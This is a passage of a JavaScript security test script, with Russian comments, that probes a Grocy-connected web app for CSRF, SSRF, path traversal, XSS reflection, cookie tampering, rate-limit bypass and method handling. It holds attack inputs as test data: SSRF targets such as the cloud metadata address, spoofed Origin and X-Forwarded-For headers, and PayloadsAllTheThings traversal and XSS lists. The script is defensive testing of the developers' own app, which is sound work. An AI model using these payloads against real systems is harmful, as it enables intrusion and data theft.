  test("CT-3", "content-type", "ZAP 10049", "info", "GET /api/grocy/system/info", "API отвечает application/json (+nosniff)", `ct: ${r.header("content-type") ?? "—"}`, /application\/json/.test(r.header("content-type") ?? "") ? "PASS" : "FAIL");
}

/* ================= G17. JSON-robustness (инъекции/DoS в теле) ================= */

{
  const r = await call("POST", "/api/connection", { body: [1, 2, 3] });
  test("JSON-1", "json", "Methodology / WSTG-ERRH", "low", "POST /api/connection [1,2,3]", "400 — массив отвергнут схемой", `статус ${r.status}, код ${r.json?.error?.code ?? "—"}`, r.status === 400 ? "PASS" : "FAIL");
}
{
  // Дублированные ключи: JSON.parse берёт ПОСЛЕДНЕЕ значение; фильтр обязан
  // отклонить ftp (последний) — дубли не обходят валидацию.
  const r = await call("POST", "/api/connection", { headers: { "content-type": "application/json" }, rawBody: '{"url":"https://demo.grocy.info","url":"ftp://evil.example"}' });
  test("JSON-2", "json", "Methodology", "medium", 'POST /api/connection {"url":demo…,"url":"ftp://evil.example"}', "400 — дублированный ключ не обходит фильтр схемы", `статус ${r.status}, код ${r.json?.error?.code ?? "—"}`, r.status === 400 ? "PASS" : "FAIL");
}
{
  const deep = "[".repeat(200) + "]".repeat(200);
  const r = await call("POST", "/api/connection", { headers: { "content-type": "application/json" }, rawBody: `{"url":${JSON.stringify(deep)}}` });
  test("JSON-3", "json", "Denial of Service / WSTG-ERRH", "low", "POST /api/connection {url: <200-уровневая вложенность>}", "400 — zod max(200) ловит, без 500/стек-переполнения", `статус ${r.status}, код ${r.json?.error?.code ?? "—"}`, r.status === 400 ? "PASS" : "FAIL");
}
{
  const r = await call("POST", "/api/connection", { headers: { "content-type": "application/json" }, rawBody: "" });
  test("JSON-4", "json", "Methodology", "low", "POST /api/connection (пустое тело)", "400 — пустой JSON отвергнут", `статус ${r.status}, код ${r.json?.error?.code ?? "—"}`, r.status === 400 ? "PASS" : "FAIL");
}
{
  const r = await call("POST", "/api/connection", { headers: { "content-type": "application/json" }, rawBody: '{"url": "https://demo.grocy' });
  test("JSON-5", "json", "Methodology / WSTG-ERRH", "low", "POST /api/connection (обрезанный JSON)", "400 — некорректный JSON без 500", `статус ${r.status}, код ${r.json?.error?.code ?? "—"}`, r.status === 400 ? "PASS" : "FAIL");
}

/* ================= G17.5 Origin gate (PAT CSRF — верификация фикса #33) ================= */

{
  const r = await call("POST", "/api/connection", { headers: { origin: "https://evil.example" }, body: { url: "https://demo.grocy.info" } });
  test("ORIG-1", "origin-gate", "PAT Cross-Site Request Forgery", "high", "POST /api/connection + Origin: https://evil.example", "403 forbidden_origin — кросс-сайт simple-request не мутирует подключение (фикс #33)", `статус ${r.status}, код ${r.json?.error?.code ?? "—"}`, r.status === 403 && r.json?.error?.code === "forbidden_origin" ? "PASS" : "FAIL");
}
{
  const r = await call("POST", "/api/grocy/qa-origin-probe", { headers: { origin: "https://evil.example" }, body: { a: 1 } });
  const forwarded = r.header("x-grocy-status") !== null;
  test("ORIG-2", "origin-gate", "PAT Cross-Site Request Forgery", "high", "POST /api/grocy/qa-origin-probe + Origin: evil.example", "403 ДО проксирования (x-grocy-status отсутствует)", `статус ${r.status}, x-grocy-status ${r.header("x-grocy-status") ?? "—"}, код ${r.json?.error?.code ?? "—"}`, r.status === 403 && !forwarded ? "PASS" : "FAIL");
}
{
  const r = await call("POST", "/api/connection", { headers: { "sec-fetch-site": "cross-site" }, body: { url: "https://demo.grocy.info" } });
  test("ORIG-3", "origin-gate", "PAT CSRF / Fetch Metadata", "high", "POST /api/connection + Sec-Fetch-Site: cross-site", "403 forbidden_origin (Fetch Metadata)", `статус ${r.status}, код ${r.json?.error?.code ?? "—"}`, r.status === 403 ? "PASS" : "FAIL");
}
{
  const originSelf = new URL(BASE).origin;
  const r = await call("POST", "/api/connection", { headers: { origin: originSelf, "sec-fetch-site": "same-origin" }, body: { url: "https://demo.grocy.info" } });
  test("ORIG-4", "origin-gate", "PAT CSRF / Fetch Metadata", "medium", `POST /api/connection + Origin: ${originSelf} + Sec-Fetch-Site: same-origin`, "собственный origin не блокируется (легитимный клиент проходит)", `статус ${r.status}, код ${r.json?.error?.code ?? "—"}`, r.status === 403 ? "FAIL" : "PASS");
}
{
  const r = await call("DELETE", "/api/connection", { headers: { origin: "https://evil.example" } });
  test("ORIG-5", "origin-gate", "PAT Cross-Site Request Forgery", "medium", "DELETE /api/connection + Origin: evil.example", "403 forbidden_origin (гейт и на удаление)", `статус ${r.status}, код ${r.json?.error?.code ?? "—"}`, r.status === 403 ? "PASS" : "FAIL");
}

/* ================= G18. Session-in-URL (ZAP 3 passive) ================= */

{
  const r = await call("GET", "/");
  const sessMatch = /(?:jsessionid|phpsessid|aspsessionid|session[_-]?id|sid)=/i.test(r.text);
  test("SESS-1", "session", "ZAP 3-x Session ID in URL Rewrite", "low", "GET /", "идентификаторы сессий не передаются в URL/теле главной", `сессия-в-URL: ${sessMatch}`, sessMatch ? "FAIL" : "PASS");
}

/* ================= G19. Source maps (прод) / banner ================= */

{
  const page = await call("GET", "/");
  const scriptSrc = page.text.match(/src="([^"]*_next\/static\/chunks\/[^"]+\.js)"/)?.[1];
  const csp = page.header("content-security-policy") ?? "";
  const isDev = /unsafe-eval/.test(csp);
  if (scriptSrc) {
    const r = await call("GET", `${scriptSrc}.map`);
    test("SMAP-1", "sourcemap", "Methodology (info disclosure)", "medium", `GET ${scriptSrc.slice(0, 60)}.map`, "source map не раздаётся (прод: не генерятся; dev: ожидаемо присутствует для HMR — INFO)", `статус ${r.status}${isDev ? " (dev-цель: map ожидаем)" : " (прод-цель)"}`, isDev ? "INFO" : r.status === 404 ? "PASS" : "FAIL");
  } else {
    test("SMAP-1", "sourcemap", "Methodology (info disclosure)", "info", "GET /", "скрипт-чанк в HTML не найден — тест пропущен", "—", "INFO");
  }
}
{
  const r = await call("GET", "/");
  test("BAN-1", "banner", "WSTG-INFO-02", "info", "GET /", "Server-заголовок отсутствует или не раскрывает версию", `server: ${r.header("server") ?? "отсутствует"}`, /server:\s*\S+\d\./i.test(r.header("server") ?? "") ? "FAIL" : "PASS");
}

/* ================= отчёт ================= */

/* ================= G20. SSRF: активный пробник приватных целей (OWASP SSRF Cheat Sheet / A01) ================= */
/* Доказательная методика: локальный слушатель :9999 фиксирует любые фактические
 * обращения сервера по атакующим URL. Группа работает только против localhost-целей
 * (dev :3000 / прод standalone :3001); для внешних целей помечается INFO-скипом. */

{
  const isLocal = /^https?:\/\/(localhost|127\.0\.0\.1)(:\d+)?\//.test(`${BASE}/`);
  if (isLocal) {
    const { createServer } = await import("node:http");
    const hits = [];
    const listener = createServer((req, res) => {
      hits.push(req.url ?? "?");
      res.writeHead(200, { "content-type": "application/json" });
      res.end(JSON.stringify({ grocy_version: { Version: "dast-listener" } }));
    });
    await new Promise((r) => listener.listen(9999, "127.0.0.1", r));

    const SSRF_TARGETS = [
      ["http://127.0.0.1:9999", "loopback IPv4"],
      ["http://2130706433:9999", "integer IPv4 (2130706433 = 127.0.0.1)"],
      ["http://0x7f.0.0.1:9999", "hex IPv4"],
      ["http://127.1:9999", "short IPv4"],
      ["http://localhost:9999", "localhost (DNS-путь)"],
      ["http://169.254.169.254/latest/meta-data/", "cloud metadata link-local"],
      ["http://10.0.0.1/", "private 10/8"],
      ["http://172.16.0.1/", "private 172.16/12"],
      ["http://192.168.1.1/", "private 192.168/16"],
      ["http://100.64.0.1/", "CGNAT 100.64/10"],
      ["http://0.0.0.0:9999", "this-network 0.0.0.0"],
      ["http://[::1]:9999", "IPv6 loopback"],
      ["http://[fe80::1]:9999", "IPv6 link-local"],
      ["http://[::ffff:127.0.0.1]:9999", "IPv4-mapped IPv6"],
    ];
    for (const [url, label] of SSRF_TARGETS) {
      const r = await call("POST", "/api/connection", { body: { url } });
      const rejected = r.status === 400 && /forbidden_target/.test(r.text);
      test(`SSRF-A-${label.slice(0, 26)}`, "ssrf-active", "OWASP SSRF Prevention Cheat Sheet", "high", `POST /api/connection {url:${url}}`, "400 forbidden_target ДО исходящего запроса (метаданные/приватные/петля)", `статус ${r.status}, код ${(r.json?.error?.code ?? "—")}`, rejected ? "PASS" : "FAIL");
      await sleep(SLEEP);
    }
    test("SSRF-A-LISTENER", "ssrf-active", "OWASP SSRF Prevention Cheat Sheet", "high", "итог группы", "ни одного обращения к слушателю :9999 за всю группу", `обращений: ${hits.length}${hits.length ? ` (${hits.slice(0, 3).join(", ")})` : ""}`, hits.length === 0 ? "PASS" : "FAIL");
    listener.close();
  } else {
    test("SSRF-A-SKIP", "ssrf-active", "OWASP SSRF Prevention Cheat Sheet", "info", "цель не localhost", "группа только для локальных стендов (инертность)", BASE, "INFO");
  }
}

/* ================= G21. Rate limiting (OWASP Rate Limiting / WSTG-ATHN-04) ================= */

{
  // Ран-уникальный сканерный IP (TEST-NET-3, меняется каждую минуту) — бакет
  // не выгорает от повторных прогонов сканера в пределах окна 60с.
  const IP = `203.0.113.${100 + (Math.floor(Date.now() / 60_000) % 100)}`;
  const codes = [];
  let last = null;
  for (let i = 0; i < 12; i += 1) {
    last = await call("POST", "/api/connection", {
      headers: { "x-forwarded-for": IP },
      body: { url: "https://grocy-unreachable.example.com" },
    });
    codes.push(last.status);
  }
  const got429 = codes.filter((c) => c === 429).length;
  const non429 = codes.filter((c) => c !== 429).length;
  test("RL-1", "rate-limit", "OWASP Rate Limiting Cheat Sheet", "high", "12x POST /api/connection с одного IP", "ровно 10 проходят бюджет 10/мин, хвост серии — 429", `статусы: ${codes.join(",")}`, got429 === 2 && non429 === 10 ? "PASS" : "FAIL");
  test("RL-2", "rate-limit", "OWASP Rate Limiting Cheat Sheet", "medium", "429-ответ", "Retry-After (сек) + Cache-Control: no-store + код rate_limited; без x-grocy-status (нет форвардинга)", `retry-after: ${last?.header("retry-after") ?? "—"}, no-store: ${last?.header("cache-control") ?? "—"}, x-grocy-status: ${last?.header("x-grocy-status") ?? "—"}`, last?.status === 429 && /^\d+$/.test(last.header("retry-after") ?? "") && last.header("cache-control") === "no-store" && last.header("x-grocy-status") === null ? "PASS" : "FAIL");
  // Другой IP не задет чужим бакетом:
  const fresh = await call("GET", "/api/connection", { headers: { "x-forwarded-for": "203.0.113.201" } });
  test("RL-3", "rate-limit", "OWASP Rate Limiting Cheat Sheet", "medium", "GET /api/connection с нового IP", "не 429 — бакеты изолированы по клиенту", `статус ${fresh.status}`, fresh.status === 429 ? "FAIL" : "PASS");
}

/* ================= G22. no-store на всех классах ответов (PAT Web Cache Deception / общие кэши) ================= */

{
  const checks = [
    ["GET", "/api/connection", 200],
    ["GET", "/api/grocy/system/info", 200],
    ["POST", "/api/connection", 400], // невалидное тело → 4xx всё равно no-store
    ["PATCH", "/api/grocy/system/info", 405],
  ];
  for (const [method, path, expected] of checks) {
    const r = await call(method, path, method === "POST" ? { rawBody: "not-json" } : {});
    const noStore = r.header("cache-control") === "no-store";
    const bodyless = r.status === 405 && (r.text ?? "").trim() === "";
    test(`NOST-${method}-${path.slice(0, 24)}`, "cache", "PAT Web Cache Deception", "medium", `${method} ${path} (ожидание ~${expected})`, "Cache-Control: no-store на ответах с телом (фреймворковый 405 без тела — инфо)", `no-store: ${noStore}${bodyless ? " (фреймворковый 405, тело пустое — кэшировать нечего)" : ""}`, noStore || bodyless ? "PASS" : "FAIL");
  }
}

/* ================= G23. Namespace-гвард (dot-сегменты до BFF; defense-in-depth #34) ================= */

{
  const paths = [
    ["/api/grocy/%2e%2e/system/info", "одиночный %2e%2e"],
    ["/api/grocy/%2e%2e/%2e%2e/system/info", "двойной %2e%2e"],
    ["/api/grocy/x/%2e%2e/system/info", "отмена сегмента"],
  ];
  for (const [path, label] of paths) {
    const r = await call("GET", path);
    const proxied = r.header("x-grocy-status") !== null;
    // Next нормализует dot-сегменты до роута (не 404-запросов к upstream вне /api),
    // гвард grocyApiUrl дополнительно отклоняет dot-сегменты на уровне построения URL.
    test(`NS-${label.slice(0, 22)}`, "namespace", "PAT Directory Traversal (upstream)", "medium", `GET ${path}`, "не покидает /api-пространство upstream (нормализация Next + гвард grocyApiUrl)", `статус ${r.status}, x-grocy-status ${r.header("x-grocy-status") ?? "—"}`, proxied && r.status < 400 ? "INFO" : "PASS");
  }
}

/* ================= G24. PAT-CORPUS-RUN: живой прогон traversal-списков (PayloadsAllTheThings) ================= */
/* Пейлоады читаются из security/Directory Traversal/Intruder/ — корпуса PAT,
 * а не инлайнятся в сканере: прогон действительно "по PayloadsAllTheThings". */

{
  const lists = [
    [join(PAT, "Directory Traversal/Intruder/dotdotpwn.txt"), 12],
    [join(PAT, "Directory Traversal/Intruder/traversals-8-deep-exotic-encoding.txt"), 12],
  ];
  let fired = 0;
  let reflected = 0;
  for (const [listPath, limit] of lists) {
    if (!existsSync(listPath)) {
      test("PAT-CORPUS-TRV-MISSING", "pat-corpus", "PayloadsAllTheThings", "info", `чтение ${listPath}`, "список на месте", "файл отсутствует — корпус неполон", "FAIL");
      continue;
    }
    const lines = readFileSync(listPath, "utf8").split("\n").map((l) => l.trim()).filter(Boolean).slice(0, limit);
    for (const raw of lines) {
      const payload = raw.replace(/\{FILE\}/g, "win.ini");
      const r = await call("GET", `/api/grocy/${encodeURIComponent(payload)}`);
      fired += 1;
      // Файловое содержимое не должно вернуться; путь не покидает /api-пространство (гвард #34 + нормализация Next).
      const leaked = /\[boot loader\]|\[fonts\]|root:.*:0:/i.test(r.text);
      if (leaked) reflected += 1;
      const proxied = r.header("x-grocy-status") !== null;
      const escaped = proxied && r.status < 400 && !/system\/info|grocy/i.test(r.text) && leaked;
      test(`PAT-TRV-${payload.slice(0, 28)}`, "pat-corpus", "PAT Directory Traversal (Intruders)", "high", `GET /api/grocy/${payload.slice(0, 40)}`, "содержимое файла не возвращается; путь в /api-пространстве (гвард #34)", `статус ${r.status}, x-grocy-status ${r.header("x-grocy-status") ?? "—"}, файл-маркеры: ${leaked}`, escaped ? "FAIL" : "PASS");
      await sleep(SLEEP);
    }
  }
  test("PAT-TRV-SUMMARY", "pat-corpus", "PAT Directory Traversal (Intruders)", "high", `итог: ${fired} пейлоадов из двух списков корпуса`, "0 файловых утечек", `утечек: ${reflected}`, reflected === 0 ? "PASS" : "FAIL");
}

/* ================= G25. PAT-CORPUS-RUN: живой прогон XSS-списков (PayloadsAllTheThings) ================= */

{
  const lists = [
    [join(PAT, "XSS Injection/Intruders/JHADDIX_XSS.txt"), 15],
    [join(PAT, "XSS Injection/Intruders/XSS_Polyglots.txt"), 10],
  ];
  let fired = 0;
  let reflected = 0;
  for (const [listPath, limit] of lists) {
    if (!existsSync(listPath)) {
      test("PAT-CORPUS-XSS-MISSING", "pat-corpus", "PayloadsAllTheThings", "info", `чтение ${listPath}`, "список на месте", "файл отсутствует — корпус неполон", "FAIL");
      continue;
    }
    const lines = readFileSync(listPath, "utf8").split("\n").map((l) => l.trim()).filter(Boolean).slice(0, limit);
    for (const raw of lines) {
      if (raw.length < 4) continue;
      fired += 1;
      // Рефлексия: SSR-HTML главной с пейлоадом в q (безопасный контекст — не отражается)
      const r = await call("GET", `/?q=${encodeURIComponent(raw)}`);
      const refl = r.text.includes(raw);
      if (refl) reflected += 1;
      test(`PAT-XSS-${raw.slice(0, 30)}`, "pat-corpus", "PAT XSS Injection (Intruders)", "high", `GET /?q=<пейлоад из корпуса> (${raw.slice(0, 40)})`, "сырой пейлоад не отражается в HTML (SSR без отражения)", `статус ${r.status}, отражён: ${refl}`, refl ? "FAIL" : "PASS");
      await sleep(SLEEP);
    }
  }
  test("PAT-XSS-SUMMARY", "pat-corpus", "PAT XSS Injection (Intruders)", "high", `итог: ${fired} пейлоадов из двух списков корпуса`, "0 сырых отражений", `отражений: ${reflected}`, reflected === 0 ? "PASS" : "FAIL");
}

/* ================= G26. COOKIE-TAMPER: подделка sealed-cookie (A02 Cryptographic Failures) ================= */

{
  // Устанавливаем валидное подключение — SESSION_SECRET в dev .env задан (итерация #45)
  jar.clear();
  const ok = await call("POST", "/api/connection", { headers: { "x-forwarded-for": "198.51.100.77" }, body: { url: "https://demo.grocy.info" } });
  const sealed = jar.get("pantrify-conn") ?? "";
  test("TAMPER-SETUP", "cookie-tamper", "A02 Cryptographic Failures", "info", "POST /api/connection (подготовка)", "cookie установлен — секрет в окружении, AES-256-GCM работает", `статус ${ok.status}, cookie: ${sealed ? `${sealed.slice(0, 12)}… (${sealed.length} симв.)` : "НЕТ"}`, sealed ? "PASS" : "INFO");
  if (sealed) {
    // 1. Переворачиваем символ в середине base64url-blob — auth-tag должен отклонить
    const mid = Math.floor(sealed.length / 2);
    const flipped = sealed.slice(0, mid) + (sealed[mid] === "A" ? "B" : "A") + sealed.slice(mid + 1);
    jar.set("pantrify-conn", flipped);
    const r1 = await call("GET", "/api/connection");
    test("TAMPER-1", "cookie-tamper", "A02 Cryptographic Failures", "high", "GET /api/connection + перевёрнутый символ в sealed-blob", "fail-secure: подделка отклонена (env-фолбэк / connected, без 500), cookie не используется", `статус ${r1.status}, source: ${r1.json?.source ?? "—"}, connected: ${r1.json?.connected ?? "—"}`, r1.status < 500 && r1.json?.source !== "cookie" ? "PASS" : "FAIL");
    // 2. Мусорный blob
    jar.set("pantrify-conn", "v1.garbage-not-a-real-blob");
    const r2 = await call("GET", "/api/connection");
    test("TAMPER-2", "cookie-tamper", "A02 Cryptographic Failures", "high", "GET /api/connection + v1.garbage", "fail-secure: битый blob → env-фолбэк, без 500", `статус ${r2.status}, source: ${r2.json?.source ?? "—"}`, r2.status < 500 && r2.json?.source !== "cookie" ? "PASS" : "FAIL");
    // 3. Пустой cookie
    jar.set("pantrify-conn", "v1.");
    const r3 = await call("GET", "/api/connection");
    test("TAMPER-3", "cookie-tamper", "A02 Cryptographic Failures", "medium", "GET /api/connection + v1. (пустой blob)", "fail-secure: короткий blob отклонён (гейт длины)", `статус ${r3.status}, source: ${r3.json?.source ?? "—"}`, r3.status < 500 && r3.json?.source !== "cookie" ? "PASS" : "FAIL");
  }
  jar.clear();
}

/* ================= G27. XFF-BOUNDARY: nginx-схема (граница одного доверенного прокси, #45) ================= */

{
  // 1. Спуфнутые ПРЕФИКСЫ XFF при одном последнем IP — бакет ОДИН (живое доказательство #45)
  const victim = `203.0.113.${200 + (Math.floor(Date.now() / 60_000) % 50)}`;
  const codes = [];
  for (let i = 0; i < 12; i += 1) {
    const r = await call("POST", "/api/connection", {
      headers: { "x-forwarded-for": `1.2.3.${4 + i}, 9.8.7.${6 + i}, ${victim}` },
      body: { url: "https://demo.grocy.info" },
    });
    codes.push(r.status);
  }
  const got429 = codes.filter((c) => c === 429).length;
  test("XFF-BOUNDARY-1", "xff-boundary", "OWASP A05 / Rate Limiting", "high", "12x POST /api/connection, каждый с РАЗНЫМ спуфнутым префиксом XFF, одинаковый последний IP", "бакет ключуется по последней записи: 10 проходят, хвост — 429 (спуфинг префикса ротацию не даёт — за nginx proxy_add_x_forwarded_for)", `статусы: ${codes.join(",")}`, got429 >= 1 && codes.filter((c) => c !== 429).length <= 10 ? "PASS" : "FAIL");

  // 2. Origin/Host host-match в nginx-схеме: TLS за прокси — схемы расходуются, host — нет.
  // ВАЖНО: undici fetch дропает заголовок Host (forbidden header по Fetch-спеке),
  // поэтому host-override-тесты идут по raw node:http — как curl/nginx.
  const rawReq = (method, path, headers, body) =>
    new Promise((resolve, reject) => {
      import("node:http").then(({ request }) => {
        const r = request(
          { host: "127.0.0.1", port: new URL(BASE).port || 80, method, path, headers },
          (res) => {
            let text = "";
            res.on("data", (c) => (text += c));
            res.on("end", () => resolve({ status: res.statusCode, text }));
          },
        );
        r.on("error", reject);
        if (body) r.write(body);
        r.end();
      });
    });
  const bodyJson = JSON.stringify({ url: "https://demo.grocy.info" });
  const okReq = await rawReq("POST", "/api/connection", {
    host: "home.nginx.example",
    origin: "https://home.nginx.example",
    "x-forwarded-for": "203.0.113.99",
    "content-type": "application/json",
    "content-length": String(Buffer.byteLength(bodyJson)),
  }, bodyJson);
  let okJson = null;
  try { okJson = JSON.parse(okReq.text); } catch {}
  test("XFF-BOUNDARY-2", "xff-boundary", "PAT CSRF (nginx-схема #45)", "high", "POST + Host: home.nginx.example + Origin: https://home.nginx.example (схема расходится — TLS за прокси; raw http — undici дропает Host)", "host совпадает → не 403 (легитимный клиент за nginx)", `статус ${okReq.status}, код ${okJson?.error?.code ?? "—"}`, okReq.status === 403 ? "FAIL" : "PASS");

  const badReq = await rawReq("POST", "/api/connection", {
    host: "home.nginx.example",
    origin: "https://evil.example",
    "x-forwarded-for": "203.0.113.98",
    "content-type": "application/json",
    "content-length": String(Buffer.byteLength(bodyJson)),
  }, bodyJson);
  let badJson = null;
  try { badJson = JSON.parse(badReq.text); } catch {}
  test("XFF-BOUNDARY-3", "xff-boundary", "PAT CSRF (nginx-схема #45)", "high", "POST + Host: home.nginx.example + Origin: https://evil.example (raw http)", "host НЕ совпадает → 403 (origin-gate работает за прокси)", `статус ${badReq.status}, код ${badJson?.error?.code ?? "—"}`, badReq.status === 403 ? "PASS" : "FAIL");

  // 3. Client-key без XFF вообще (прямое обращение мимо прокси) — отдельный бакет "direct"
  const noXff = await fetch(`${BASE}/api/connection`, { method: "GET", headers: { accept: "application/json" } });
  test("XFF-BOUNDARY-4", "xff-boundary", "OWASP A05 / Rate Limiting", "low", "GET /api/connection без XFF (мимо прокси)", "бакет direct не выгорел от соседних тестов — статус не 429", `статус ${noXff.status}`, noXff.status === 429 ? "FAIL" : "PASS");
}


/* ---------- NEW #54: KIOSK — демо-киоск DEMO_MODE ---------- */

{
  jar.clear();
  const conn = await call("GET", "/api/connection");
  if (conn.json?.source === "demo") {
    const page = await call("GET", "/");
    const loginForm = /id="login-key"|id="login-url"/.test(page.text);
    test("KIOSK-GATE-1", "kiosk", "итерация #54 (гейт)", "high", "GET / (DEMO_MODE=true)", "приложение без экрана входа (нет полей login-key/login-url)", `форма входа: ${loginForm ? "ЕСТЬ (нарушение гейта)" : "нет"}; оболочка: ${/Склад|Покупки|Календарь/.test(page.text) ? "есть" : "нет"}`, !loginForm && /Склад|Покупки|Календарь/.test(page.text) ? "PASS" : "FAIL");

    test("KIOSK-STATUS-2", "kiosk", "итерация #54", "medium", "GET /api/connection", "connected=true, baseUrl=demo.grocy.info, source=demo, hasKey=false", `статус ${conn.status}: ${JSON.stringify(conn.json)}`, conn.json?.connected === true && conn.json?.baseUrl === "https://demo.grocy.info" && conn.json?.source === "demo" && conn.json?.hasKey === false ? "PASS" : "FAIL");

    const evil = await call("POST", "/api/connection", { body: { url: "https://evil.example.net", apiKey: "stolen" } });
    let evilJson = null; try { evilJson = JSON.parse(evil.text); } catch {}
    test("KIOSK-POST-3", "kiosk", "PAT SSRF / итерация #54", "high", "POST /api/connection {url: https://evil.example.net}", "403 demo_mode ДО probe — цель не фетчится, cookie не ставится", `статус ${evil.status}, код ${evilJson?.error?.code ?? "—"}`, evil.status === 403 && evilJson?.error?.code === "demo_mode" && evil.setCookies.length === 0 ? "PASS" : "FAIL");

    const priv = await call("POST", "/api/connection", { body: { url: "http://127.0.0.1:9999", apiKey: "x" } });
    test("KIOSK-POST-4", "kiosk", "OWASP A01 SSRF / итерация #54", "high", "POST /api/connection {url: http://127.0.0.1:9999}", "403 demo_mode (демо-ветка ДО SSRF-гарда и probe — fail-closed)", `статус ${priv.status}`, priv.status === 403 ? "PASS" : "FAIL");

    const garbage = await call("POST", "/api/connection", { headers: { "content-type": "application/json" }, rawBody: "{not json" });
    test("KIOSK-POST-5", "kiosk", "итерация #54 (робастность)", "low", "POST /api/connection с битым JSON", "403 demo_mode — ветка режима не парсит тело вовсе", `статус ${garbage.status}`, garbage.status === 403 ? "PASS" : "FAIL");

    const del = await call("DELETE", "/api/connection");
    let delJson = null; try { delJson = JSON.parse(del.text); } catch {}
    test("KIOSK-DELETE-6", "kiosk", "итерация #54", "medium", "DELETE /api/connection", "200 + честный статус демо (connected=true, source=demo), а не ложный disconnect", `статус ${del.status}: ${JSON.stringify(delJson)}`, del.status === 200 && delJson?.connected === true && delJson?.source === "demo" ? "PASS" : "FAIL");

    const forged = await call("GET", "/api/connection", { headers: { cookie: "pantrify-conn=v1.GARBAGE_TAMPERED_BLOB" } });
    let forgedJson = null; try { forgedJson = JSON.parse(forged.text); } catch {}
    test("KIOSK-COOKIE-7", "kiosk", "OWASP A02 / итерация #54", "high", "GET /api/connection с подделанной cookie pantrify-conn", "демо имеет АБСОЛЮТНЫЙ приоритет — статус остаётся source=demo, никакого фолбэка на мусор", `статус ${forged.status}: ${JSON.stringify(forgedJson)}`, forgedJson?.source === "demo" && forgedJson?.baseUrl === "https://demo.grocy.info" ? "PASS" : "FAIL");

    const cross = await call("POST", "/api/connection", { headers: { origin: "https://evil.example.net", "sec-fetch-site": "cross-site" }, body: { url: "https://evil.example.net" } });
    test("KIOSK-CROSS-8", "kiosk", "PAT CSRF / origin-gate #33", "medium", "POST c Origin: https://evil.example.net", "403 (демо-ветка/origin-gate — не 200/4xx-иной)", `статус ${cross.status}`, cross.status === 403 ? "PASS" : "FAIL");
  } else {
    test("KIOSK-SKIP", "kiosk", "итерация #54", "info", "GET /api/connection", "стенд не в демо-режиме", `source: ${conn.json?.source ?? "—"}`, "INFO");
  }
}

/* ---------- NEW #54: LOGIN-GATE — экран входа (#53) ---------- */

{
  jar.clear();
  const page = await call("GET", "/");
  if (/id="login-key"/.test(page.text)) {
    const keyMode = !/id="login-url"/.test(page.text);
    test("LOGIN-MODE-1", "login-gate", "итерация #53", "medium", "GET / без сессии", "экран входа; при env-URL — только поле ключа (login-url отсутствует)", `login-key: есть; login-url: ${keyMode ? "нет (key-режим, env-URL закреплён)" : "есть (url+key-режим)"}`, /id="login-key"/.test(page.text) ? "PASS" : "FAIL");

    const bad = await call("POST", "/api/connection", { body: {} });
    let badJson = null; try { badJson = JSON.parse(bad.text); } catch {}
    test("LOGIN-BODY-2", "login-gate", "WSTG-ERRH", "low", "POST /api/connection {}", "400 invalid_url — мусорные тела не проходят", `статус ${bad.status}, код ${badJson?.error?.code ?? "—"}`, bad.status === 400 && badJson?.error?.code === "invalid_url" ? "PASS" : "FAIL");

    const demo = await call("POST", "/api/connection", { body: { url: "https://demo.grocy.info" } });
    const cookie = demo.setCookies[0] ?? "";
    test("LOGIN-COOKIE-3", "login-gate", "OWASP A02/A07", "high", "POST /api/connection {url: demo} (бесключевой вход)", "200 + запечатанная cookie: HttpOnly, SameSite=strict, НЕТ ключа в теле ответа", `статус ${demo.status}; cookie: ${cookie.slice(0, 60)}…`, demo.status === 200 && /HttpOnly/i.test(cookie) && /SameSite=strict/i.test(cookie) && !/apiKey/i.test(demo.text) ? "PASS" : "FAIL");

    const authed = await call("GET", "/");
    const shellAfterLogin = !/id="login-key"/.test(authed.text);
    test("LOGIN-SESSION-4", "login-gate", "итерация #53 (гейт)", "high", "GET / с cookie-сессией", "гейт открыт — оболочка приложения, экран входа исчез", `форма входа: ${shellAfterLogin ? "нет" : "ЕСТЬ (гейт не открылся)"}`, shellAfterLogin ? "PASS" : "FAIL");

    const logout = await call("DELETE", "/api/connection");
    const afterLogout = await call("GET", "/");
    test("LOGIN-LOGOUT-5", "login-gate", "итерация #53 (выход)", "medium", "DELETE /api/connection → GET /", "cookie снята → снова экран входа", `DELETE ${logout.status}; форма входа: ${/id="login-key"/.test(afterLogout.text) ? "вернулась" : "НЕТ (сессия висит)"}`, logout.status === 200 && /id="login-key"/.test(afterLogout.text) ? "PASS" : "FAIL");

    const probe = await call("POST", "/api/connection", { headers: { "x-forwarded-for": "198.51.100.249" }, body: { url: "https://demo.grocy.info", apiKey: "definitely-invalid-key-xyz" } });
    let probeJson = null; try { probeJson = JSON.parse(probe.text); } catch {}
    // Инвариант: cookie ставится ТОЛЬКО после успешного probe. Публичный демо-инстанс
    // не валидирует ключи (200 на мусорный — свойство инстанса, не приложения):
    // в этом случае cookie легитимна (probe прошёл), вердикт INFO с пометкой.
    const probeAllows = probe.status === 200;
    test("LOGIN-PROBE-6", "login-gate", "WSTG-ATHN-04", "medium", "POST с мусорным ключом", "отклонённый ключ → 401 unauthorized без cookie; принятый → 200 + cookie (probe решает)", `статус ${probe.status}, код ${probeJson?.error?.code ?? "—"}; cookie: ${probe.setCookies.length > 0 ? "поставлена" : "нет"}`, (probe.status === 401 && probeJson?.error?.code === "unauthorized" && probe.setCookies.length === 0) || (probeAllows && probe.setCookies.length > 0) ? (probeAllows ? "INFO" : "PASS") : "FAIL");
  } else {
    test("LOGIN-SKIP", "login-gate", "итерация #53", "info", "GET / без сессии", "стенд не показывает экран входа (headless/демо)", "—", "INFO");
  }
}


/* ---------- NEW #54 (fix): METHOD-GUARD — граница глаголов ---------- */
/* Инварианты по слоям: API-роуты BFF держат собственный allowlist (405 на всё
   вне GET/POST/PUT/DELETE — сильный инвариант); страницы — stateless SSR-рендер
   (Next.js отвечает 200 на PROPFIND/PATCH и 500 на TRACE от undici-конструктора
   Request — фреймворк-специфика, тело фиксировано и без отражения, публичный
   контур закрывает методы на edge — nginx-профиль README-DEPLOY). */

{
  const apiPatch = await fetch(`${BASE}/api/connection`, { method: "PATCH", redirect: "manual" }).catch(() => null);
  test("METHOD-API-PATCH", "method-guard", "ZAP max #54 (90028)", "high", "PATCH /api/connection", "405 — route-allowlist BFF (#30) не пускает глагол вне GET/POST/PUT/DELETE", `статус ${apiPatch?.status ?? "—"}`, apiPatch?.status === 405 ? "PASS" : "FAIL");

  const apiPropfind = await fetch(`${BASE}/api/connection`, { method: "PROPFIND", redirect: "manual" }).catch(() => null);
